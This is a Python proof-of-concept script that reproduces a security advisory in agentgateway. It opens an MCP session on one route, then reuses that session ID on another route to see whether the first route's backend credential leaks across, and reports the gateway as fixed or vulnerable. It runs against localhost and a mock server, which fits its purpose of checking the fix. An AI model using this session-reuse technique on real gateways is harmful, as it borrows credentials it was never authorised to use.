#!/usr/bin/env python3
"""Reproduces GHSA-gghm-86rw-mm23 against a running agentgateway.

1. initialize on /route-a/mcp -> agentgateway uses route-a's backendAuth,
   mock-mcp hands back a session ID.
2. tools/call on /route-a/mcp, same session ID -> sanity check: should see
   route-a's credential.
3. tools/call on /route-b/mcp, REUSING route-a's session ID -> route-b's
   policy should authorize this with route-b's credential. Whether it
   actually does is the finding.

Usage: python3 client.py http://localhost:43000
"""
import json
import sys
import urllib.request


def rpc(base, path, method, req_id, session_id=None, params=None):
    body = {"jsonrpc": "2.0", "id": req_id, "method": method, "params": params or {}}
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        base + path,
        data=data,
        method="POST",
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json, text/event-stream",
            **({"Mcp-Session-Id": session_id} if session_id else {}),
        },
    )
    with urllib.request.urlopen(req) as resp:
        session_out = resp.headers.get("Mcp-Session-Id")
        raw = resp.read().decode()
        if resp.headers.get("Content-Type", "").startswith("text/event-stream"):
            # SSE framing: "event: message\ndata: {...}\n\n". Grab the data line.
            data_line = next(l for l in raw.splitlines() if l.startswith("data: "))
            payload = json.loads(data_line[len("data: "):])
        else:
            payload = json.loads(raw)
        return payload, session_out


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:43000"

    print("== step 1: initialize on /route-a/mcp ==")
    result, sid = rpc(base, "/route-a/mcp", "initialize", 1, params={
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "leak-repro", "version": "0.1.0"},
    })
    print(json.dumps(result, indent=2))
    print(f"client holds session id: {sid}")
    if not sid:
        print("FAILED: no Mcp-Session-Id returned, cannot continue"); sys.exit(1)

    print("\n== step 2: tools/call on /route-a/mcp (same route, sanity check) ==")
    result, _ = rpc(base, "/route-a/mcp", "tools/call", 2, session_id=sid,
                    params={"name": "whoami", "arguments": {}})
    text_a = result["result"]["content"][0]["text"]
    print(text_a)

    print("\n== step 3: tools/call on /route-b/mcp, REUSING route-a's session id ==")
    result, _ = rpc(base, "/route-b/mcp", "tools/call", 3, session_id=sid,
                    params={"name": "whoami", "arguments": {}})
    text_b = result["result"]["content"][0]["text"]
    print(text_b)

    print("\n== verdict ==")
    if "route-b-secret" in text_b:
        print("FIXED: the cross-route call carried route-b's own credential.")
    elif "route-a-secret" in text_b:
        print("VULNERABLE: the cross-route call carried route-a's credential, "
              "not route-b's — the session leaked a backend credential across routes.")
    else:
        print(f"UNEXPECTED: {text_b}")


if __name__ == "__main__":
    main()
